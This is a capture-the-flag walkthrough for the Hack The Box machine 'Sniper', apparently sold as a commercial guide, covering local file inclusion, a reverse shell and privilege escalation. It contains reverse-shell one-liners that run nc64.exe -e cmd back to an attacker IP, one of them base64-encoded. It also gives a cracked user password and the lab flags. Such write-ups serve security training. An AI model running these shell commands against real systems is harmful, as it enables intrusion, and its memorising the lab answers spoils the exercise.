# ⚡ SecLabs Playbook: Sniper

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Sniper** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Sniper` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports under 1000 are listening on Sniper?

* **Observed Evidence / Output:** 4

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the GET parameter on the website that is vulnerable to local file inclusion (LFI)?

* **Observed Evidence / Output:** lang

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the full path on Sniper to the file that holds session information about the session with id 923nktm0vmmi12qrptls332t5o?

* **Observed Evidence / Output:** C:\windows\temp\sess_923nktm0vmmi12qrptls332t5o

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

```jsx
printf 'cmd /c "\\10.10.14.8\share\nc64.exe -e cmd.exe 10.10.14.8 443"' \
| iconv -f UTF-8 -t UTF-16LE \
| base64 -w0
```

![step_10.png](./images/step_10.png)

**Are "$" characters allowed in usernames?**

* **Observed Evidence / Output:** no

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What directory on the webserver is the current working directory?

* **Observed Evidence / Output:** C:\inetpub\wwwroot\blog

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the chris user's password on Sniper?

* **Observed Evidence / Output:** 36mEAhz/B8xQ~2VM

![step_13.png](./images/step_13.png)

```jsx
Credenciales
```

```jsx
$User = 'Sniper\Chris'
$Pass = '36mEAhz/B8xQ~2VM'
$Sec  = ConvertTo-SecureString $Pass -AsPlainText -Force
$Cred = [pscredential]::new($User, $Sec)
```

```jsx
Ejecutar un comando como ese usuario (sin UI)
```

```jsx
Start-Process -FilePath cmd.exe -ArgumentList '/c whoami' -Credential $Cred -NoNewWindow -Wait

Invoke-Command -ScriptBlock { \\10.10.14.8\share\nc64.exe -e cmd 10.10.14.8 9001 } -Credential $cred -Computer localhost
```

> **Assessment Query / Target Milestone:** Submit the flag located on the chris user's desktop.

* **Observed Evidence / Output:** c2d3083534c336df8467dd0502d4db46

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

**Into what directory does the CEO want Chris to deliver the updated documentation?**

* **Observed Evidence / Output:** C:\Docs

![step_18.png](./images/step_18.png)

> **Assessment Query / Target Milestone:** What is the file extension for the expected documentation?

* **Observed Evidence / Output:** chm

![step_19.png](./images/step_19.png)

> **Assessment Query / Target Milestone:** What user opens `.chm` files saved into `C:\Docs\`?

* **Observed Evidence / Output:** administrator

![step_20.png](./images/step_20.png)

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** 4f5f23a81880d4bbba2bd57c53eb8423

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

![step_23.png](./images/step_23.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
